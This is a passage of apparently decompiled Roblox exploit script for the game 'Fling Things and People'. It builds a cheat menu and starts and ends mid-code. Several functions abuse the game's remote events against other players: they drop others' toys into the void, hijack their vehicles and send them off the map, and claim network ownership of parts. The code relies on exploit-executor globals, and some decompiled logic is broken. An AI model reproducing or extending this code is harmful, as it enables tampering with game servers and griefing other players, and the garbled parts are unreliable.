t1.value2 = t1.value1.CreateWindow

local uDim23 = uDim22(0.5, 1)

t1.value2 = t1.value2(t1.value1, {
	Title = "",
	Icon = "123471792428526",
	IconSize = uDim2,
	Size = t1.value3,
	Footer = "Fling Things and people",
	SidebarCompacted = true,
	SidebarCompactWidth = 65,
	SearchbarSize = uDim23,
	CornerRadius = 20,
	BackgroundImage = "rbxassetid://113045155501434"
})
t2.value109 = t1.value2
t1.value2 = ipairs

local Main = t2.value1.ScreenGui:WaitForChild("Main")

for _, child in t1.value2(Main:GetChildren()) do
	local isImageLabel = child:IsA("ImageLabel")

	if isImageLabel then
		isImageLabel = child.ScaleType == Enum.ScaleType.Stretch
	end

	if isImageLabel then
		child.ImageTransparency = 0.65
	end
end

t2.value110 = Instance.new("Sound")
t2.value110.SoundId = "rbxassetid://137402801272072"
t2.value110.Volume = 3
t2.value110.Parent = game:GetService("SoundService")
t2.value110:Play()
t2.value110.Ended:Once(function()
	t2.value110:Destroy()
end)

local v798 = t2.value109:AddTab({
	Name = "Main",
	Icon = "user",
	Description = "player settings"
})

t1.value2 = t2.value109:AddTab({
	Name = "Target",
	Icon = "target",
	Description = "Target options"
})
t1.value1 = t2.value109
t1.value3 = {
	Name = "Keybind",
	Icon = "keyboard",
	Description = "keybinds"
}

local v799 = t1.value1:AddTab(t1.value3)

t1.value3 = t2.value109:AddTab({
	Name = "Visual",
	Icon = "eye",
	Description = "visual enhancements"
})
t1.value1 = t2.value109:AddTab({
	Name = "UI Settings",
	Icon = "settings",
	Description = "customize ui"
})

local t28 = {
	Main = v798,
	Attack = t1.value2,
	Keybind = v799,
	ESP = t1.value3,
	Settings = t1.value1
}
local Invisibility = t28.Main:AddLeftGroupbox("Invisibility", "shield")

Invisibility:AddDivider("Invisibility")
Invisibility:AddToggle("AntiGrab", {
	Text = "Anti Grab",
	Default = false,
	Tooltip = "Anti Grab"
})
t2.value8.AntiGrab:OnChanged(function()
	if t2.value8.AntiGrab.Value then
		t2.value47()
		t2.value1:Notify({
			Title = "Anti Grab",
			Description = "ON",
			Time = 1
		})
	else
		t2.value48()
		t2.value1:Notify({
			Title = "Anti Grab",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiGucci", {
	Text = "Anti Auto Gucci",
	Default = false,
	Tooltip = "Anti Gucci"
}):AddKeyPicker("AntiGucciKey", {
	Default = "V",
	SyncToggleState = true,
	Mode = "Toggle",
	Text = "Anti Gucci Keybind",
	NoUI = false
})
t1.value3 = t2.value8.AntiGucci
t1.value3:OnChanged(function()
	if _G.IsUnloading then
		return
	end

	if not _G.ToggleGucciV12 then
		return
	end

	task.spawn(function()
		_G.ToggleGucciV12(t2.value8.AntiGucci.Value)
	end)

	if t2.value8.AntiGucci.Value then
		t2.value1:Notify({
			Title = "Anti Auto Gucci",
			Description = "ON",
			Time = 1
		})

		return
	end

	t2.value1:Notify({
		Title = "Anti Auto Gucci",
		Description = "OFF",
		Time = 1
	})
end)
Invisibility:AddToggle("AntiLag", {
	Text = "Anti Input Lag",
	Default = false,
	Tooltip = "Anti Lag"
}):AddKeyPicker("AntiLagKey", {
	Default = "C",
	SyncToggleState = true,
	Mode = "Toggle",
	Text = "Anti Lag Key",
	NoUI = false
})
t2.value8.AntiLag:OnChanged(function()
	t2.value33(t2.value8.AntiLag.Value)

	if t2.value8.AntiLag.Value then
		t2.value1:Notify({
			Title = "Anti Lag",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti Lag",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiBanana", {
	Text = "Anti Banana",
	Default = false,
	Tooltip = "AntiBanana"
}):AddKeyPicker("AntiBananaKey", {
	Default = "B",
	SyncToggleState = true,
	Mode = "Toggle",
	Text = "Anti Banana Key",
	NoUI = false
})
t2.value8.AntiBanana:OnChanged(function()
	DeleteLocalT = t2.value8.AntiBanana.Value

	if not DeleteLocalT then
		t2.value1:Notify({
			Title = "Anti Banana",
			Description = "AntiBanana OFF",
			Time = 1
		})

		return
	end

	if DeleteLocalT then
		task.spawn(function()
			while true do
				if not DeleteLocalT then
					return
				end

				local now = tick()
				local v803 = false

				while true do
					local v804 = tick() - now < 4 and not v803

					if v804 then
						v804 = DeleteLocalT
					end

					if not v804 then
						break
					end

					v803 = v803 or v255()

					if not v803 then
						task.wait(0.5)
					end

					continue
				end

				local Character = t2.value37.Character

				if Character then
					Character = Character:FindFirstChildOfClass("Humanoid")
				end

				local DeleteLocalT_

				if Character then
					DeleteLocalT_ = DeleteLocalT
				else
					DeleteLocalT_ = Character
				end

				if DeleteLocalT_ then
					Character.Died:Wait()
				end

				if DeleteLocalT then
					t2.value37.CharacterAdded:Wait()
					task.wait(1)
				end

				continue
			end
		end)
	end

	if Monitoring then
		t2.value1:Notify({
			Title = "Anti Banana",
			Description = "AntiBanana ON",
			Time = 1
		})

		return
	end

	Monitoring = true
	task.spawn(function()
		while DeleteLocalT do
			local Character = t2.value37.Character
			local Humanoid

			if Character then
				Humanoid = Character:FindFirstChildOfClass("Humanoid")
			else
				Humanoid = Character
			end

			if Character and Humanoid then
				if t2.value49(Character) then
					Humanoid.HipHeight = 2
				else
					if DeleteLocalT then
						t2.value49(t2.value37.Character)
					end

					repeat
						task.wait()
					until not DeleteLocalT or t2.value49(t2.value37.Character)
				end
			end

			task.wait()
		end

		Monitoring = false
	end)
	t2.value1:Notify({
		Title = "Anti Banana",
		Description = "AntiBanana ON",
		Time = 1
	})
end)
Invisibility:AddToggle("AntiBlob", {
	Text = "Anti Blob",
	Default = false,
	Tooltip = "Anti Blob"
})
t1.value3 = t2.value8.AntiBlob
t1.value3:OnChanged(function()
	AntiBlobT = t2.value8.AntiBlob.Value

	if AntiBlobT then
		AntiBlobF()
		t2.value1:Notify({
			Title = "Anti Blob",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti Blob",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiExplode", {
	Text = "Anti Explosion",
	Default = false,
	Tooltip = "Anti Explosion"
})
t2.value8.AntiExplode:OnChanged(function()
	_G.AntiExplosionT = t2.value8.AntiExplode.Value

	if _G.AntiExplosionT then
		if t2.value63.Character then
			t2.value34(t2.value63.Character)
		end

		if _G.AntiExplosionCharConn then
			_G.AntiExplosionCharConn:Disconnect()
		end

		_G.AntiExplosionCharConn = t2.value63.CharacterAdded:Connect(function(character)
			task.wait(0.2)
			t2.value34(character)
		end)
		t2.value1:Notify({
			Title = "Anti Explosion",
			Description = "Anti Explosion ON",
			Time = 1
		})

		return
	end

	if _G.AntiExplosionC then
		_G.AntiExplosionC:Disconnect()
		_G.AntiExplosionC = nil
	end

	if not _G.AntiExplosionCharConn then
		t2.value1:Notify({
			Title = "Anti Explosion",
			Description = "Anti Explosion OFF",
			Time = 1
		})

		return
	end

	_G.AntiExplosionCharConn:Disconnect()
	_G.AntiExplosionCharConn = nil
	t2.value1:Notify({
		Title = "Anti Explosion",
		Description = "Anti Explosion OFF",
		Time = 1
	})
end)
Invisibility:AddToggle("AntiFire", {
	Text = "Anti Burn",
	Default = false,
	Tooltip = "Anti Burn"
})
t1.value3 = t2.value8.AntiFire
t1.value3:OnChanged(function()
	t2.value62 = t2.value8.AntiFire.Value

	if not t2.value62 then
		if t2.value8.AntiFire.Value then
			t2.value1:Notify({
				Title = "Anti Burn",
				Description = "ON",
				Time = 1
			})
		else
			t2.value1:Notify({
				Title = "Anti Burn",
				Description = "OFF",
				Time = 1
			})
		end

		return
	end

	task.spawn(function()
		local Map = workspace:WaitForChild("Map", 5)

		if Map then
			Map = Map:WaitForChild("Hole", 5)
		end

		if Map then
			Map = Map:WaitForChild("PoisonSmallHole", 5)
		end

		if Map then
			Map = Map:WaitForChild("ExtinguishPart", 5)
		end

		if not Map then
			return
		end

		while t2.value62 do
			local Character = t2.value37.Character

			if Character then
				Character = Character:FindFirstChild("Head")
			end

			if Character then
				Map.Transparency = 1
				Map.CastShadow = false

				if Map:FindFirstChild("Tex") then
					Map.Tex.Transparency = 1
				end

				Map.Size = Vector3.new(0, 0, 0)
				Map.CFrame = Character.CFrame
				task.wait()
				Map.CFrame = Character.CFrame * CFrame.new(0, 3, 0)
			end

			task.wait()
		end

		if not Map then
			return
		end

		Map.Size = Vector3.new(103.904, 7.5, 95.142)
		Map.CFrame = CFrame.new(157.075, -58.821, 287.346)
		Map.Transparency = 0.5
		Map.CastShadow = true

		if not Map:FindFirstChild("Tex") then
			return
		end

		Map.Tex.Transparency = 0
	end)

	if t2.value8.AntiFire.Value then
		t2.value1:Notify({
			Title = "Anti Burn",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti Burn",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiMassless", {
	Text = "Anti Massless",
	Default = false,
	Tooltip = "Anti Massless"
})
t1.value3 = t2.value8.AntiMassless
t1.value3:OnChanged(function()
	masslessT = t2.value8.AntiMassless.Value

	if masslessT then
		masslessF()
		t2.value1:Notify({
			Title = "Anti Massless",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti Massless",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiSnowball", {
	Text = "Anti Ragdoll",
	Default = false,
	Tooltip = "Anti Snowball (Ragdoll Walk)"
})
t1.value3 = t2.value8.AntiSnowball
t1.value3:OnChanged(function()
	t2.value81 = t2.value8.AntiSnowball.Value

	if t2.value81 then
		startRagdollWalk()
		t2.value1:Notify({
			Title = "Anti Ragdoll",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti Ragdoll",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiInPlot", {
	Text = "Anti InPlot",
	Default = false,
	Tooltip = "Reparent to SpawnedInToys"
})
t1.value3 = t2.value8.AntiInPlot
t1.value3:OnChanged(function()
	t2.value61.Enabled = t2.value8.AntiInPlot.Value

	local Enabled = t2.value61.Enabled

	if not Enabled then
		if Enabled then
			t2.value61.Running = true
			task.spawn(v314)
			t2.value1:Notify({
				Title = "Anti InPlot",
				Description = "ON",
				Time = 1
			})
		else
			t2.value1:Notify({
				Title = "Anti InPlot",
				Description = "OFF",
				Time = 1
			})
		end

		return
	end

	Enabled = not t2.value61.Running

	if Enabled then
		t2.value61.Running = true
		task.spawn(v314)
		t2.value1:Notify({
			Title = "Anti InPlot",
			Description = "ON",
			Time = 1
		})
	else
		t2.value1:Notify({
			Title = "Anti InPlot",
			Description = "OFF",
			Time = 1
		})
	end
end)
Invisibility:AddToggle("AntiReleaseToggle", {
	Text = "Anti Input",
	Default = false
})
t1.value3 = t2.value8.AntiReleaseToggle
t1.value3:OnChanged(function()
	local Value = t2.value8.AntiReleaseToggle.Value

	getgenv().AntiDeathT = Value

	if not Value then
		return
	end

	AntiDeathF()
end)
Invisibility:AddToggle("AntiVoid", {
	Text = "Anti Void",
	Default = false,
	Tooltip = "Anti Void"
})
t2.value8.AntiVoid:OnChanged(function()
	if t2.value8.AntiVoid.Value then
		workspace.FallenPartsDestroyHeight = -50000
	else
		workspace.FallenPartsDestroyHeight = -100
	end
end)
Invisibility:AddToggle("AntiLoop", {
	Text = "Anti Loop",
	Default = false,
	Tooltip = "Allows you to escape from group kills/kicks"
})
t1.value3 = t2.value8.AntiLoop
t1.value3:OnChanged(function()
	if t2.value8.AntiLoop.Value then
		t2.value52()

		if v281(true) then
			t2.value1:Notify({
				Title = "Anti Loop",
				Description = "ON (Position Locked)",
				Time = 2
			})

			return
		else
			t2.value8.AntiLoop:SetValue(false)

			return
		end
	else
		v281(false)
		t2.value1:Notify({
			Title = "Anti Loop",
			Description = "OFF",
			Time = 1
		})
	end
end)
t1.value3 = Invisibility:AddDependencyBox()
t1.value1 = t2.value8.AntiLoop
t1.value3:SetupDependencies({
	{ t1.value1, true }
})
t1.value3:AddSlider("AntiLoopRadius", {
	Text = "Radius",
	Default = 8,
	Min = 1,
	Max = 50000,
	Rounding = 0
})

local AntiLoopRadius = t2.value7.AntiLoopRadius

function t1.value2()
	t2.value51.Radius = t2.value7.AntiLoopRadius.Value
end

AntiLoopRadius:OnChanged(t1.value2)
t1.value3:AddSlider("AntiLoopSteps", {
	Text = "Steps",
	Default = 8,
	Min = 4,
	Max = 32,
	Rounding = 0
})

local AntiLoopSteps = t2.value7.AntiLoopSteps

function t1.value2()
	t2.value51.StepCount = t2.value7.AntiLoopSteps.Value
end

AntiLoopSteps:OnChanged(t1.value2)

function t2.value111()
	local LocalPlayer2 = game.Players.LocalPlayer
	local Character = LocalPlayer2.Character

	if not Character then
		return
	end

	if AntiGrabTP_Active then
		return
	end

	local v817 = workspace:WaitForChild(LocalPlayer2.Name .. "SpawnedInToys")
	local ReplicatedStorage2 = game:GetService("ReplicatedStorage")
	local StickyPartEvent = ReplicatedStorage2.PlayerEvents.StickyPartEvent
	local SetNetworkOwner_ = ReplicatedStorage2.GrabEvents.SetNetworkOwner
	local SpawnToyRemoteFunction = ReplicatedStorage2.MenuToys.SpawnToyRemoteFunction
	local DestroyToy = ReplicatedStorage2.MenuToys.DestroyToy

	local function v823()
		local DisplayName = LocalPlayer2.DisplayName
		local Name = LocalPlayer2.Name
		local v826 = string.format("[ %s ] ( @%s )", DisplayName, Name)
		local pairs_ = pairs
		local workspace_2 = workspace

		for _, child in pairs_(workspace_2.GetChildren(workspace_2)) do
			if child.Name == "PlayerCharacterLocationDetector" then
				for _, child2 in pairs(child.GetChildren(child)) do
					local isBoolValue = child2:IsA("BoolValue")

					if isBoolValue then
						isBoolValue = child2.Name == v826
					end

					if isBoolValue then
						return child
					end
				end
			end
		end

		return nil
	end

	while true do
		if false then
			local NinjaShuriken = not AntiKickT and v817:FindFirstChild("NinjaShuriken")

			if not NinjaShuriken then
				return
			end

			pcall(function()
				DestroyToy:FireServer(NinjaShuriken)
			end)

			return
		end

		local AntiKickT_ = AntiKickT and Character

		if AntiKickT_ then
			AntiKickT_ = Character.Parent
		end

		if not AntiKickT_ or AntiGrabTP_Active then
			break
		end

		task.wait()

		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

		if not (HumanoidRootPart and Character:FindFirstChild("Torso")) then
			continue
		end

		local v837 = v823()

		if v837 then
			referencePosition = v837.Position
		end

		local RagdollTouchedHitbox = HumanoidRootPart:FindFirstChild("RagdollTouchedHitbox")

		if not RagdollTouchedHitbox then
			continue
		end

		local v839 = CFrame.new(0.05, -0.3, 0) * CFrame.Angles(190, 0, 0)
		local NinjaShuriken = v817:FindFirstChild("NinjaShuriken")
		local StickyPart

		if NinjaShuriken then
			StickyPart = NinjaShuriken:FindFirstChild("StickyPart")
		end

		if NinjaShuriken then
			NinjaShuriken:FindFirstChild("SoundPart")
		end

		if not StickyPart then
			if not pcall(function()
				task.spawn(function()
					SpawnToyRemoteFunction:InvokeServer("NinjaShuriken", SCF.CFrame, Vector3.new(0, 0, 0))
				end)
			end) then
				continue
			end

			for _ = 0, 10 do
				task.wait(0.05)
				NinjaShuriken = v817:FindFirstChild("NinjaShuriken")

				if NinjaShuriken then
					break
				end
			end

			if not NinjaShuriken then
				continue
			end

			StickyPart = NinjaShuriken:FindFirstChild("StickyPart")

			local SoundPart = NinjaShuriken:FindFirstChild("SoundPart")

			if StickyPart then
				StickyPart.CanQuery = false
			end

			if SoundPart then
				SoundPart.CanQuery = false
			end

			if not StickyPart then
				continue
			end
		end

		local function v844()
			SetNetworkOwner_:FireServer(StickyPart, StickyPart.CFrame)
			DestroyGrabLine:FireServer(StickyPart)
		end

		pcall(v844)

		if (referencePosition - StickyPart.Position).Magnitude > 8 then
			pcall(function()
				DestroyToy:FireServer(NinjaShuriken)
			end)
		elseif StickyPart:FindFirstChild("PartOwner") then
			pcall(function()
				DestroyToy:FireServer(NinjaShuriken)
			end)
		else
			local StickyWeld = StickyPart:FindFirstChild("StickyWeld")

			if not StickyWeld or StickyWeld.Part1 ~= RagdollTouchedHitbox then
				StickyPartEvent:FireServer(StickyPart, RagdollTouchedHitbox, v839)

				for _ = 0, 10 do
					task.wait(0.05)
					StickyWeld = StickyPart:FindFirstChild("StickyWeld")

					local v847

					if StickyWeld then
						v847 = StickyWeld.Part1 == RagdollTouchedHitbox
					else
						v847 = StickyWeld
					end

					if v847 then
						break
					end
				end
			end

			local v848

			if StickyWeld then
				v848 = StickyWeld.Part1 == RagdollTouchedHitbox
			else
				v848 = StickyWeld
			end

			if v848 then
				while true do
					if StickyWeld then
						if StickyWeld.Part1 == RagdollTouchedHitbox then
							StickyWeld = RagdollTouchedHitbox.Parent
						else
							StickyWeld = false
						end
					end

					if not StickyWeld or (not AntiKickT or AntiGrabTP_Active) then
						break
					end

					task.wait(0.05)

					local NinjaShuriken2 = v817:FindFirstChild("NinjaShuriken")

					if not NinjaShuriken2 then
						break
					end

					local StickyPart2 = NinjaShuriken2:FindFirstChild("StickyPart")

					if not StickyPart2 then
						break
					end

					StickyWeld = StickyPart2:FindFirstChild("StickyWeld")

					if not StickyWeld or StickyWeld.Part1 ~= RagdollTouchedHitbox then
						break
					end
				end
			end

			if not AntiKickT or AntiGrabTP_Active then
				if NinjaShuriken then
					local Parent = NinjaShuriken.Parent
				end

				if v874 then
					pcall(function()
						DestroyToy:FireServer(NinjaShuriken)
					end)
				end

				break
			end
		end

		continue
	end
end

t2.value112 = {
	Enabled = false,
	ExpectingGlitchSpawn = false,
	Connection = nil
}
Invisibility:AddToggle("AntiKick", {
	Text = "Anti Kick",
	Default = false
})

local AntiKick = t2.value8.AntiKick

t1.value1 = AntiKick.OnChanged
t1.value1(AntiKick, function()
	local AntiKickType = t2.value7.AntiKickType

	if AntiKickType then
		AntiKickType = t2.value7.AntiKickType.Value == "Stick Part"
	end

	if AntiKickType then
		AntiKickT = t2.value8.AntiKick.Value

		if AntiKickT then
			task.spawn(t2.value111)
			t2.value1:Notify({
				Title = "Anti Kick",
				Description = "Stick Part Mode ON",
				Time = 2
			})

			return
		else
			t2.value1:Notify({
				Title = "Anti Kick",
				Description = "Stick Part Mode OFF",
				Time = 1
			})

			return
		end
	end

	t2.value112.Enabled = t2.value8.AntiKick.Value

	if t2.value112.Enabled then
		t2.value1:Notify({
			Title = "Anti Kick",
			Description = "Auto Mode ON",
			Time = 2
		})

		if t2.value112.Connection then
			t2.value112.Connection:Disconnect()
		end

		local Character = t2.value6.Character

		if Character then
			local Humanoid = Character:FindFirstChild("Humanoid")
			local v856

			if Humanoid then
				v856 = Humanoid.Health > 0
			else
				v856 = Humanoid
			end

			if v856 then
				t2.value112.ExpectingGlitchSpawn = true
				Humanoid.Health = 0
			end
		end

		t2.value112.Connection = t2.value6.CharacterAdded:Connect(function(character)
			if not t2.value112.Enabled then
				return
			end

			local Humanoid = character:WaitForChild("Humanoid", 10)

			if not Humanoid then
				return
			end

			if t2.value112.ExpectingGlitchSpawn then
				task.wait()

				if t2.value112.Enabled then
					Humanoid.Health = 0
					t2.value112.ExpectingGlitchSpawn = false

					return
				else
					return
				end
			end

			task.delay(0.5, function()
				local v858 = false

				for _, child in pairs(t2.value35:GetChildren()) do
					if child.Name == "PlayerCharacterLocationDetector" then
						local HumanoidRootPart = character:FindFirstChild("HumanoidRootPart")

						if HumanoidRootPart then
							HumanoidRootPart = (child.Position - HumanoidRootPart.Position).Magnitude < 10
						end

						if HumanoidRootPart then
							v858 = true
						end
					end
				end

				if v858 then
					t2.value1:Notify({
						Title = "Anti Kick",
						Description = "PLCD Remaining",
						Time = 2
					})
				else
					t2.value1:Notify({
						Title = "Anti Kick",
						Description = "PLCD Clean",
						Time = 2
					})
				end
			end)

			local function v862()
				if not t2.value112.Enabled then
					return
				end

				t2.value112.ExpectingGlitchSpawn = true
			end

			Humanoid.Died:Connect(v862)
		end)

		return
	end

	t2.value1:Notify({
		Title = "Anti Kick",
		Description = "OFF",
		Time = 1
	})
	t2.value112.Enabled = false
	t2.value112.ExpectingGlitchSpawn = false

	if not t2.value112.Connection then
		return
	end

	t2.value112.Connection:Disconnect()
	t2.value112.Connection = nil
end)
t1.value3 = { "Break PLCD", "Stick Part" }
Invisibility:AddDropdown("AntiKickType", {
	Values = t1.value3,
	Default = "Break PLCD",
	Text = "Type"
})
t1.value1 = t28.Main:AddLeftGroupbox("Entire", "server")
t1.value1:AddDivider("Entire")

function AntiBananaF()
	local cFrame = CFrame.new(0, -999999999, 0)
	local vector3 = Vector3.new(0, -999999999, 0)
	local LocalPlayer2 = game.Players.LocalPlayer
	local t29 = {}

	local function v867()
		local Plots = workspace:FindFirstChild("Plots")

		if Plots then
			for i = 1, 5 do
				local v870 = Plots:FindFirstChild("Plot" .. i)

				if v870 then
					local PlotSign = v870:FindFirstChild("PlotSign")

					if PlotSign then
						local ThisPlotsOwners = PlotSign:FindFirstChild("ThisPlotsOwners")

						if ThisPlotsOwners then
							local StringValue = ThisPlotsOwners:FindFirstChildOfClass("StringValue")

							if StringValue then
								StringValue = StringValue.Value == LocalPlayer2.Name
							end

							if StringValue then
								return i
							end
						end
					end
				end
			end

			return nil
		else
			return nil
		end
	end

	local t30 = {
		CupMugWhite = true,
		CupMugBrown = true,
		FoodBanana = true,
		FoodBread = true,
		FoodBroccoli = true,
		FoodCakePink = true,
		FoodCoconut = true,
		FoodDippyEgg = true,
		FoodDonut = true,
		FoodFrenchFries = true,
		FoodHamburger = true,
		FoodHotdog = true,
		FoodMayonnaise = true,
		FoodMeatStick = true,
		FoodMushroomPoison = true,
		FoodPizzaCheese = true,
		FoodPizzaPepperoni = true,
		FoodSodaCan = true,
		PoopPile = true,
		PoopPileSparkle = true,
		InstrumentBrassBugle = true,
		InstrumentBrassTrumpet = true,
		InstrumentDrumBongos = true,
		InstrumentDrumSnare = true,
		InstrumentGuitarAcoustic = true,
		InstrumentGuitarBanjo = true,
		InstrumentGuitarLyre = true,
		InstrumentGuitarUkulele = true,
		InstrumentGuitarViolin = true,
		InstrumentPianoKeyboard = true,
		InstrumentPianoMelodica = true,
		InstrumentVoiceMicrophone = true,
		InstrumentWoodwindOcarina = true,
		InstrumentWoodwindSaxophone = true,
		InstrumentBrassVuvuzela = true
	}

	local function v875(p59)
		if not (p59 and p59.Parent) then
			return
		end

		if t29[p59] then
			return
		end

		local HoldPart = p59:FindFirstChild("HoldPart")

		if not HoldPart then
			return
		end

		local HoldItemRemoteFunction = HoldPart:FindFirstChild("HoldItemRemoteFunction")
		local v878 = HoldPart.FindFirstChild(HoldPart, "DropItemRemoteFunction")

		if not (HoldItemRemoteFunction and v878) then
			return
		end

		t29[p59] = true
		task.spawn(function()
			local Character = LocalPlayer2.Character

			if not Character then
				t29[p59] = nil

				return
			end

			local function v880()
				HoldItemRemoteFunction:InvokeServer(p59, Character)
				v878:InvokeServer(p59, cFrame, vector3)
			end

			local ok2 = pcall(v880)

			if not (not ok2 or p59.Parent) then
				return
			end

			task.wait(1)

			if not p59.Parent then
				return
			end

			t29[p59] = nil
		end)
	end

	while true do
		if not AntiBananaT then
			return
		end

		task.wait()

		local Character = LocalPlayer2.Character

		if not (Character and Character.Parent) then
			continue
		end

		local v884 = v867()
		local v885, v886, v887 = ipairs(game.Players:GetPlayers())
		local t31 = {}

		while true do
			local v889

			v887, v889 = v885(v886, v887)

			if not v887 then
				break
			end

			if v889 == LocalPlayer2 then
				continue
			end

			if WhiteListMode then
				local v890 = false

				for _, v in ipairs(t2.value67) do
					if v889.Name == v then
						v890 = true

						break
					end
				end

				if v890 then
					continue
				end
			end

			local workspace_2 = workspace
			local Name = v889.Name
			local v895 = workspace_2.FindFirstChild(workspace_2, Name .. "SpawnedInToys")

			if v895 then
				local GetChildren = v895.GetChildren

				for _, v in ipairs(GetChildren(v895)) do
					if t30[v.Name] then
						table.insert(t31, v)
					end
				end
			end

			continue
		end

		local PlotItems = workspace:FindFirstChild("PlotItems")

		if PlotItems then
			for i = 1, 5 do
				if i ~= v884 then
					local v901 = PlotItems:FindFirstChild("Plot" .. i)

					if v901 then
						for _, child in ipairs(v901.GetChildren(v901)) do
							if t30[child.Name] then
								table.insert(t31, child)
							end
						end
					end
				end
			end
		end

		local v904, v905, v906 = ipairs(t31)

		while true do
			local v907

			v906, v907 = v904(v905, v906)

			if not (v906 and AntiBananaT) then
				break
			end

			v875(v907)
		end

		for k, _ in pairs(t29) do
			if not k.Parent then
				t29[k] = nil
			end
		end

		continue
	end
end
function AntiBlobUseF()
	task.spawn(function()
		local FallenPartsDestroyHeight = workspace.FallenPartsDestroyHeight
		local v911 = FallenPartsDestroyHeight <= -50000 and -49999 or (FallenPartsDestroyHeight <= -100 and -99 or -100)
		local cFrame = CFrame.new(0, v911, 9999)
		local LocalPlayer2 = game.Players.LocalPlayer
		local t32 = {
			"CreatureBlobman",
			"TractorRed",
			"TractorOrange",
			"TractorGreen",
			"SantaSleigh"
		}
		local t33 = {}

		while true do
			if not AntiBlobUseT then
				return
			end

			task.wait(0.1)

			local Character = LocalPlayer2.Character
			local HumanoidRootPart

			if Character then
				HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
			else
				HumanoidRootPart = Character
			end

			local Humanoid

			if Character then
				Humanoid = Character:FindFirstChildOfClass("Humanoid")
			else
				Humanoid = Character
			end

			if not (Character and (HumanoidRootPart and Humanoid)) then
				continue
			end

			local v919 = nil
			local Plots = workspace:FindFirstChild("Plots")

			if Plots then
				for i = 1, 5 do
					local ThisPlotsOwners = Plots:FindFirstChild("Plot" .. i)

					if ThisPlotsOwners then
						ThisPlotsOwners = ThisPlotsOwners.FindFirstChild(ThisPlotsOwners, "PlotSign")
					end

					if ThisPlotsOwners then
						ThisPlotsOwners = ThisPlotsOwners:FindFirstChild("ThisPlotsOwners")
					end

					if ThisPlotsOwners then
						ThisPlotsOwners = ThisPlotsOwners:FindFirstChildOfClass("StringValue")
					end

					if ThisPlotsOwners then
						ThisPlotsOwners = ThisPlotsOwners.Value == LocalPlayer2.Name
					end

					if ThisPlotsOwners then
						v919 = i

						break
					end
				end
			end

			local ipairs_ = ipairs
			local v924, v925, v926 = ipairs_(game.Players:GetPlayers())

			local function v927(p60)
				local t34 = {}

				for _, child in ipairs(p60:GetChildren()) do
					local isModel = child:IsA("Model")

					if isModel then
						isModel = table.find(t32, child.Name)
					end

					if isModel and child:FindFirstChild("VehicleSeat") then
						local VehicleSeat = child:FindFirstChildOfClass("VehicleSeat")
						local Occupant

						if VehicleSeat then
							Occupant = VehicleSeat.Occupant
						else
							Occupant = VehicleSeat
						end

						if Occupant then
							if VehicleSeat.Occupant == Humanoid then
								table.insert(t34, child)
							end
						else
							local GetDebugId = child.GetDebugId

							if not t33[tostring(GetDebugId(child))] then
								table.insert(t34, child)
							end
						end
					end
				end

				return t34
			end

			local t35 = {}

			while true do
				local v936

				v926, v936 = v924(v925, v926)

				if not v926 then
					break
				end

				if v936 == LocalPlayer2 then
					continue
				end

				if WhiteListMode then
					ipairs_ = ipairs

					local v937 = false

					for _, v in ipairs_(t2.value67) do
						if v936.Name == v then
							v937 = true
							ipairs_ = true

							break
						end
					end

					if v937 then
						continue
					end
				end

				local workspace_2 = workspace
				local v941 = workspace_2.FindFirstChild(workspace_2, v936.Name .. "SpawnedInToys")

				if v941 then
					for _, v in ipairs(v927(v941)) do
						table.insert(t35, v)
					end
				end

				continue
			end

			local PlotItems = workspace:FindFirstChild("PlotItems")

			if PlotItems then
				for i = 1, 5 do
					if i ~= v919 then
						local v946 = PlotItems:FindFirstChild("Plot" .. i)

						if v946 then
							for _, v in ipairs(v927(v946)) do
								table.insert(t35, v)
							end
						end
					end
				end
			end

			for _, v in ipairs(t35) do
				if not AntiBlobUseT then
					break
				end

				local GetDebugId = v.GetDebugId
				local v952 = tostring(GetDebugId(v))

				if not t33[v952] then
					local Character2 = LocalPlayer2.Character
					local HumanoidRootPart2

					if Character2 then
						HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
					else
						HumanoidRootPart2 = Character2
					end

					local Humanoid2

					if Character2 then
						Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
					else
						Humanoid2 = Character2
					end

					if not (Character2 and (HumanoidRootPart2 and Humanoid2)) then
						break
					end

					local VehicleSeat = v:FindFirstChildOfClass("VehicleSeat")

					if not VehicleSeat then
						break
					end

					local Occupant = VehicleSeat.Occupant

					if Occupant then
						Occupant = VehicleSeat.Occupant ~= Humanoid2
					end

					if not Occupant then
						HumanoidRootPart2.Anchored = true
						VehicleSeat:Sit(Humanoid2)

						if Humanoid2 and VehicleSeat then
							task.wait(0.1)
							Humanoid2:ChangeState(Enum.HumanoidStateType.Running)
							task.wait()

							if v.PrimaryPart then
								v:SetPrimaryPartCFrame(cFrame)
							end

							HumanoidRootPart2.Anchored = false

							if HumanoidRootPart2 and VehicleSeat then
								local connection = nil

								connection = VehicleSeat.AncestryChanged:Connect(function()
									if VehicleSeat and VehicleSeat.Parent then
										return
									end

									if connection then
										connection:Disconnect()
									end

									t33[v952] = true

									local function v959()
										t33[v952] = nil
									end

									task.delay(2, v959)
								end)
								task.delay(2, function()
									if connection then
										connection:Disconnect()
									end

									t33[v952] = true
									task.delay(2, function()
										t33[v952] = nil
									end)
								end)
							end
						end

						task.wait(0.01)

						break
					end
				end
			end

			continue
		end
	end)
end

t1.value1:AddToggle("AntiHoldItem", {
	Text = "Anti Hold Item",
	Default = false,
	Tooltip = "Anti Hold Part Active"
})

local AntiHoldItem = t2.value8.AntiHoldItem

function t1.value3()
	AntiBananaT = t2.value8.AntiHoldItem.Value

	if AntiBananaT then
		task.spawn(AntiBananaF)
		t2.value1:Notify({
			Title = "Anti Hold Item",
			Description = "ON",
			Time = 1
		})
	else
